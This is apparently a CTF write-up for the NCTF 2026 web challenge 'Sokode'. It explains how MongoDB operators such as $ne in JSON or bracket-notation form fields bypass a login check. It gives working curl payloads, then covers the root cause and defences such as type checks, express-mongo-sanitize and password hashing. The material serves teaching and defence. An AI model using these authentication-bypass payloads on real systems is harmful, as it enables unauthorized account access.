---
title: "NCTF 2026: Sokode (NoSQL injection)"
description: "Logging in without a password by slipping MongoDB operators into the form."
date: 2026-11-30 09:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web (NoSQL injection) |
| **Flag** | `NCTF{...}` (per-instance) |
| **Solved By** | **5KY11D01** |

---

![Sokode: overview](/assets/img/posts/nctf/nctf-sokode-01-brief.svg){: .shadow .rounded-10 }


### Sokode write-up

A login form backed by **MongoDB**. Unlike SQL, Mongo queries with **objects** (`{"username": "...", "password": "..."}`). If the application builds the query straight from the JSON or parameters it receives, you can slip in Mongo **operators** such as `$ne` (*not equal*) or `$gt` (*greater than*).

#### The idea

A typical auth query:

```js
db.users.findOne({ username: req.body.username, password: req.body.password })
```

If I send `password = {"$ne": null}`, the condition becomes "password **different from null**", which is **true for everyone**. We log in without knowing the password.

#### Exploitation

Two shapes, depending on how the server parses the input.

- **JSON** (if the endpoint accepts `application/json`):

  ```bash
  curl -s https://<instance>/login \
    -H 'Content-Type: application/json' \
    -d '{"username":{"$ne":null},"password":{"$ne":null}}'
  ```

  To target the admin: `{"username":"admin","password":{"$ne":null}}`.

- **Form-urlencoded with "bracket" notation** (Express plus `qs` turns it into an object):

  ```bash
  curl -s https://<instance>/login \
    --data-urlencode 'username=admin' \
    --data-urlencode 'password[$ne]=x'
  ```

Then collect the session cookie or the admin page that holds the flag.

#### The logic behind the challenge

The challenge breaks the myth that "NoSQL means no injection". The flaw does not come from the language but from **trusting the type of the input**: the code expects a *string* but receives an *object*, and Mongo interprets that object as a **sub-query**. It is the conceptual equivalent of SQL injection, transposed to the document world. The player learns to ask "what type does the application expect, and what happens if I send something else?".

#### How to defend against it

**Enforce the type** of inputs: reject anything that is not a string for `username` and `password` (`if (typeof username !== 'string') return 400`). On the Express side, sanitize with `express-mongo-sanitize` (it strips keys starting with `$` or containing `.`). And of course, **never store passwords in clear text**: use `bcrypt` or `argon2` and compare the hash, so that `{"$ne":null}` cannot "match" a password.


![Sokode: exploit run](/assets/img/posts/nctf/nctf-sokode-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
